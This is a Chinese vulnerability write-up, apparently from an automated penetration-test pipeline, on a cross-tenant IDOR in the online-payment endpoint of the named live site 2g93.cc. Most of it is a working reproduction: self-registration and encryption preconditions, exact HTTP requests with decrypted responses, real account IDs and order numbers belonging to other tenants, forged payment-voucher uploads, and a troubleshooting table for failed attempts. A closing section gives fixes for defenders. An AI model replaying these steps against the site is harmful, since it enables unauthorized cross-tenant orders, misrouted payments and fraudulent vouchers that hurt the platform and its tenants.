# 2g93.cc `unify/online/pay` 的 thirdAccountId 缺租户归属校验（跨租户建单 + 订单归属跟随调用者）

> 归类说明：本质是「按对象 id 取资源、只校验存在性、不校验归属」的 IDOR；工具侧分类枚举无 idor，归 `unauthorized`。
> 与同平台既有条目 kb#752 的区别：**同一端点、不同参数**。kb#752 打 `rateType`（汇率档决定应付额）；本条打 `thirdAccountId`（收款账户跨租户）。两条可叠加，判据互不替代。
> 本条为合并条目：finding#1668（首验：跨租户建单成立）+ finding#1812 / task#171（续验：补「订单归属跟随调用者」「凭证任意写入」「人工/提单通道不可达」「状态机不可入金」四组新证据）。

## 1. 一句话原理

```
POST /clientapi/LIVE-PAYMENT/unify/online/pay
body = SM2({"amount","requestSeq","thirdAccountId","rateType","type","activeIndex"})
```

服务端拿 `thirdAccountId` 去第三方支付账户表**按主键查存在**，查到就直接用于建单并生成 `payResult`（对方通道收银台 URL），但**没有**校验 `thirdAccount.tenant == 调用者 x-tenant-code 所属租户`。

于是产生两层解耦：

1. **收款去向 ↔ 调用者**：租户 A 的任意会员，只要拿到租户 B 的收款账户 id，就能以 A 的身份建出收款去向指向 B 收银台的真实充值单。
2. **订单归属 ↔ 收款方**（本轮新确认，决定性）：订单的租户归属由 `x-tenant-code` + token 决定，与实际收款商户（由 `thirdAccountId` 决定）**相互独立**。付款人按自己的订单往别的租户商户号打钱，本租户只做记账。

## 2. 影响（三条，按重要性）

1. **跨商户资金流错配（核心）**：会员用他租户的「支付宝小额 / 荣泰支付」账户建单，订单记在自己租户名下（可读、可撤单、可写凭证），但 `payResult` 与实际收款商户落在对方租户的通道族。收单商户与记账租户错位。
2. **租户归属可被污染**：同一张单，他租户自己的 token 读 `data:null`，调用者 token 读得到完整明细 —— 归属完全由调用者决定，`thirdAccountId` 的租户属性被忽略。可用来把他租户商户号「挂」到本租户订单流水上。
3. **支付凭证可由客户端任意控制**：`recharge/savePayVoucher` 对该单接受任意外部 URL 即 200 落库（实测写入一张外部 CDN 上的 PNG），detail 回读确认 `rechargeUrl` 落库、`updateTime` 前移。若下游存在人工凭证审核，则该材料不具可信度。

## 3. 影响边界（先读，别误报成「入金闭环」）

- 建成单恒为待支付 `status=1111` / `payTag=0`，`payResult` 指向第三方收银台 → **服务器没有给会员加钱**。
- **人工 / 提单类通道结构性不可达**：`type=1`（提单）、`type=6`（人工线下充值）经该接口，无论他租户账户 id 还是本租户自己的账户 id，**一律 `1610 第三方支付账户未配置`**（三档同形）。接口按通道类型过滤，不存在「跨租户选人工通道 → 后台凭证审核入账」路径。
- **状态机不是入金入口**：`updatePayStatus` 只能自撤单（1111 → 6666）；`updatePaymentSuccessState` / `updatePaymentFailState` 对充值单恒 `1606 支付类型错误`。
- **账务零变化**：T+0 / T+60 两轮回读 `status` 恒 1111、`payTag=null`、`updateTime` 不变；`getAccount` 六源（balance / sumRecharge / sumRechargeTimes / sumOperatorAdd / sumOperatorSubtract / sumReward / sumActivity / sumRechargeOnline / sumRechargeOffline）逐项相同（均 0.000）；`pageAccountChange` totalNum=0。
- 本档定级 medium 的依据：**多租户隔离缺失 + 资金流向错配 + 凭证可控**，但未产生结算与记账，未构成入金。其价值是为后续「回调伪造 / 验签绕过 / 金额篡改」提供「收款去向可控、归属可污染的合法订单」载体。
- 升级条件（本档未取）：若对端租户收银台按该 orderNo 回调且本平台按订单归属上分，则可升级为资损链；需另行验证回调与结算侧。

## 4. 前置条件

| 项 | 说明 |
|---|---|
| 身份 | 任意**自注册**会员 `x-auth-token`（`LIVE-MEMBER/noauth/register` 免验证码，见 kb#657），响应带 `webPublicKey` |
| 请求体 | `body = "04" + SM2(JSON, webPublicKey)`（同任务实现 sm2.py；不同实现注意密文前缀） |
| 业务头 | `x-tenant-code: <TENANT_A>`、`x-auth-token`、`x-timestamp: <ms>`、`x-device-id: <注册原值>`、`x-app-version: 2.5.1`、`x-channel: H5`、`app-info`、`lang` |
| 响应 | `response-encrypt: true`，需按站点 SM4 口径解密后再判 |
| 网络 | 必须直连：`SESS.trust_env=False`（平台代理对 2g93.cc 出现 SSL EOF） |
| 干净状态 | 会员名下无未支付充值单，否则 `1627`；用 `recharge/updatePayStatus` 自撤 |
| 目标 id | 一个**属于他租户**的真实第三方收款账户 id（19 位数字），可从该租户的 `queryPaymentWay` / 收银台通道列表取 |

## 5. 复现步骤

### 步骤 0 — 会话与余额基线

```http
GET /clientapi/LIVE-ACCOUNT/getAccountBalance HTTP/1.1
Host: 2g93.cc
x-tenant-code: <TENANT_A>
x-auth-token: <MEMBER_TOKEN>
x-timestamp: <ms>
x-device-id: <注册原值>
```

实测：HTTP 200，`response-encrypt: true`，解密 `{"success":true,"code":"200","data":"0.000"}`。
→ 顺带证明建单链路不校验余额（0 余额照样能建单）。

### 步骤 1 — 关键基线包：证明候选 id 不属于本租户（缺此步则结论不成立）

```http
GET /clientapi/LIVE-PAYMENT/queryPaymentWay?<SM2_enc("rateType=2")>&0=<同一密文串> HTTP/1.1
headers 同步骤 0
```

解密后取 `paymentAccountList` 全量账户 id，对候选 `thirdAccountId` 做**全文精确计数**（不能只看「列表里没看见」）：

| 账户 id | 在本租户账户全集中出现次数 | 结论 |
|---|---|---|
| 2109985718730870798（他租户 NO钱包） | 0 | 不属于本租户 |
| 2077316139324604466（他租户 ABpay） | 0 | 不属于本租户 |
| 自有账户 2057810628218880058（阳性对照） | 1 | 属于本租户 |
| 自有账户 2067616804078710788（阳性对照） | 1 | 属于本租户 |

> 续验批同样口径：他租户 BET365 `2018791926687797308`、`2017070530538442846`；008R `2066037883332575319`、`2058149193422442555`；本租户 LJTY 自有对照 `2065569140123029545`（88 个自有账户中计数 1）。

### 步骤 2 — 跨租户建单（PoC-A）

```http
POST /clientapi/LIVE-PAYMENT/unify/online/pay HTTP/1.1
Host: 2g93.cc
Content-Type: application/json
x-tenant-code: <TENANT_A>
x-auth-token: <MEMBER_TOKEN>
x-timestamp: <ms>
x-device-id: <注册原值>
x-app-version: 2.5.1
x-channel: H5
app-info: <APP_INFO>

body = SM2({"amount":"14","requestSeq":"1794348498767","thirdAccountId":"2109985718730870798","rateType":"2","type":"7","activeIndex":0})
```

实测 HTTP 200（解密后）：

```json
{"success":true,"code":"200","msg":"success",
 "data":{"orderNo":"2120277423939965003","tradeNo":"USDU2611110608259303","amount":"14.000",
         "status":"1111","payTag":0,
         "payResult":"https://<他租户收银台族>/web/landing?coinToken=<REDACTED>&language=zh_CN",
         "createTime":1794348505646}}
```

detail 回读：`paywayName="NO钱包"`、`exchangeRate="1.000"`、`exchangeAmount="14.000"`。

### 步骤 3 — 跨租户建单（PoC-B，第二个租户 + 第三个通道族）

```json
body = SM2({"amount":"17","requestSeq":"<ms>","thirdAccountId":"2077316139324604466","rateType":"2","type":"7","activeIndex":0})
```

实测 HTTP 200：`orderNo=2120277778190872648`、`tradeNo=TRC908237062810030080`、`status=1111`、`payTag=0`、
`payResult=https://<另一他租户收银台族>?orderNO=TRC908237062810030080`。

续验批的通道矩阵（同一 `<TENANT_A>` token，`amount=150/200`）：

| thirdAccountId | type | orderNo | payResult 主机族 |
|---|---|---|---|
| BET365 支付宝小额/荣泰支付 2018791926687797308 | 2 | 2120353348133011475 | pay.twtoukce 族 |
| 008R 微信/豌豆支付 2066037883332575319 | 3 | 2120353400003022940 | fenghuang.amolico 族 |
| 008R 账户 2058149193422442555 | 2 | 2120354197889667111 | 同族 |
| BET365 荣泰支付 2018791926687797308 | 2（amount=200） | 2120353700265803847 | sh.upsvfrw 跳转族 |
| 本租户自有 2065569140123029545（阴性对照） | 2 | 2120354144760410195 | 本租户自有通道族 |

**判据**：`payResult` 主机名落在他租户收银台族、且与阴性对照的本租户通道族不同 ⇒ 跨租户成立。

### 步骤 4 — 归属验证（决定性判据，缺此步只能说「建了单」，不能说「错配」）

```http
POST /clientapi/LIVE-PAYMENT/recharge/selectPaymentOrderList/detail
body = SM2({"orderNo":"2120353700265803847","rateType":"2"})
```

| 调用身份 | 响应 |
|---|---|
| 收款账户所属租户（BET365）token | 200 `{"success":true,"code":"200","data":null}` ← 看不到 |
| 建单调用者（LJTY）token | 200 `data.status="1111"`、`payPlatformName="荣泰支付"`、`exchangeAmount="200.000"` |

⇒ **订单归属跟随调用者，不跟随 thirdAccountId**。付款人往别的租户商户号打钱、本租户订单记账，构成跨商户资金流错配与租户账务归属污染。

### 步骤 5 — 凭证任意写入（伪造凭证面）

```http
POST /clientapi/LIVE-PAYMENT/recharge/savePayVoucher
body = SM2({"orderNo":"2120353348133011475","rechargeUrl":"https://d1amlg258182v0.cloudfront.net/image/<FILE>.png"})
```

实测：200 `{"success":true,"code":"200","msg":"success","data":null}`；detail 回读 `rechargeUrl` 已落库、`updateTime` 1794366607000→1794366637000、`status` 仍 1111。
对 2120353700265803847 同样写入成功；T+0 / T+60 两轮回读 `status` 恒 1111、`payTag=null`、`rechargeUrl` 保持伪造值、`updateTime` 不变（无自动审核通过、无自动入账）。

### 步骤 6 — 否证对照（区分「没做校验」与「根本没查库」）

| thirdAccountId | 响应 |
|---|---|
| `"0"` | `{"success":false,"code":"1610","msg":"第三方支付账户未配置","data":null,"args":[]}` |
| `"999999999999999999"`（18 位伪 id） | 同形 1610 |
| 真实他租户 id | 200 + 真实 orderNo |

⇒ 服务端**确实**按 id 查了账户（存在性校验正常），缺陷精确落在「没把账户与调用者租户绑定」。

### 步骤 7 — 影响边界回读（证明不是入金）

```
a) 状态机：POST recharge/updatePayStatus {"orderNo":...}        → 200，detail 变 status=6666（自撤单）
           POST recharge/updatePaymentSuccessState {"orderNo":...,"payType":0} → 1606「支付类型错误」
           POST recharge/updatePaymentFailState    {"orderNo":...}              → 1606
b) 人工/提单通道：type=1（他租户提单）、type=6（他租户人工线下充值）、type=6（本租户自有人工充值）
   → 一律 1610，三档同形 ⇒ 该接口按通道类型过滤，无人工审核入账路径
c) T+0 / T+60 detail：status 恒 "1111"、payTag=null、updateTime 不变、rechargeUrl 保持伪造值
d) GET /clientapi/LIVE-ACCOUNT/getAccount → 六源逐项相同 changed={}
   GET /clientapi/LIVE-ACCOUNT/getAccountBalance → "0.000"
   POST /clientapi/LIVE-ACCOUNT/pageAccountChange {dates,datee,currentPage,pageSize} → totalNum="0", items=[]
```

全程**未访问任何 payResult 第三方收银台**，只记录主机名。

### 附：汇率叠加（非新增面，记录以免误判）

跨租户账户 + `rateType=1` → orderNo=2120354285140525115，detail `exchangeRate=0.130`、`exchangeAmount=200.000`、应付 1538.461。属既有 `rateType` 未绑定通道币种轴的旧问题（见 kb#752），**不是**本 IDOR 带来的新增入金面。`rateType=3..8` 命中 `1627 已有相同金额的订单等待支付` 限流，未测（非阴性）。

## 6. 证伪条件（照抄即可自检）

- 若候选 id 在本租户 `queryPaymentWay` 全量中计数 > 0 ⇒ 它本就属于本租户，「跨租户」不成立；
- 若建单回 `1610 / 401 / 403` ⇒ 未建成单；
- 若 `payResult` 落本租户自己的通道域（与阴性对照同族）⇒ 归属未跨；
- 若**收款账户所属租户**的 token 能读到该 orderNo ⇒ 「归属跟随调用者」不成立；
- 若人工/提单通道（type=1/6）返回 200 建单 ⇒ 「人工链条不可达」不成立，需重新评估入金路径；
- 若 T+60 回读 `status` 变为 0000/2222/3333 或六源出现正数变化 ⇒ 「仅建单未结算」不成立，需按资损重定级。

## 7. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| `code=1610` | `thirdAccountId` 不是任何已配置账户（`"0"`、伪 18 位都会落这里）→ 必须用真实他租户账户 id |
| 1610 特见于 `type=1/6` | 人工/提单通道经该接口结构上不可达，不是「账户未配置」，别反复换 id 试 |
| `code=1627` | 会员名下已有未支付充值单 → `updatePayStatus` 自撤；或同金额重复单 |
| `code=1636` | 下单频控（`rechargeInterval` 10 分钟口径）→ 建单间隔 ≥65s |
| `code=1649` | 该通道/该汇率档繁忙 |
| `code=1606` | `updatePaymentSuccessState/FailState` 对充值单恒报此错，状态机不是入金入口 |
| 302 或空体 | 漏 `x-tenant-code` 或 `app-info`，头族不全会落 302 |
| 200 但 body 是密文 | `response-encrypt: true`，未解密就误判失败 |
| SSL EOF / 连接重置 | 走了平台代理 → `SESS.trust_env=False` 直连 |
| 建单成功就当入金 | `status=1111` 是待支付；必须做步骤 7 回读才能定性，否则会把「建单面」误报成「资损闭环」 |

## 8. 修复建议（写给防守方）

- 下单时 `thirdAccountId` 必须 `WHERE id=? AND tenant_id=<调用者租户>` 双条件查询，查不到统一回 1610（不区分「不存在」与「非本租户」）；
- 收款账户 id 改为租户内局部编号或加租户前缀校验，避免全局自增 id 成为跨租户游标；
- 对 `thirdAccountId` 增加「必须出现在该租户 `queryPaymentWay` 返回集合中」的服务端一致性校验；
- 订单落库时固化 `tenantId + thirdAccountId`，并在回调侧校验「回调到达账户归属 == 订单租户」；
- `savePayVoucher` 增加来源约束（仅允许本站对象存储前缀 / 白名单域名）+ 服务端拉取校验，不要把客户端提交的 URL 直接作为审核材料。

## 9. 留档（原始执行）

- **批次一（finding#1668）**：2026-11-10 22:07–22:11 UTC，执行机直连 `https://2g93.cc`（python3 requests，`SESS.trust_env=False`，`verify=False`，sm2.py 做 SM2 加解密）。逐发原文：`/root/artex/data/tasks/171/shared/thirdacc_channel_sweep2.jsonl`（48 行 / 23 个真实请求包）；脚本 `i70527/sweepA.py`–`sweepD.py`。
- **批次二（finding#1812）**：2026-11-11 03:07–03:13 UTC，同一直连方式，脚本 `i70867/{c,r1..r8}.py`；逐条 tag + 请求头 + SM2 明文 + 解密响应落盘 `/root/artex/data/tasks/171/shared/i70867_cross_tenant_manual.jsonl`。
- 订单留档（非凭据，复现判据所需）：2120277423939965003 / 2120277778190872648 / 2120353348133011475 / 2120353400003022940 / 2120353700265803847 / 2120354197889667111 / 2120354144760410195。
- 本条目已脱敏：token / memberId / 账号名 / 公钥私钥 / `payResult` 中的 coinToken、sign、token 参数均以占位符替代；租户码以 `<TENANT_A>` / `他租户` 表示；第三方收银台域名以 `<他租户收银台族>` 表示；账户 id 与 orderNo 保留。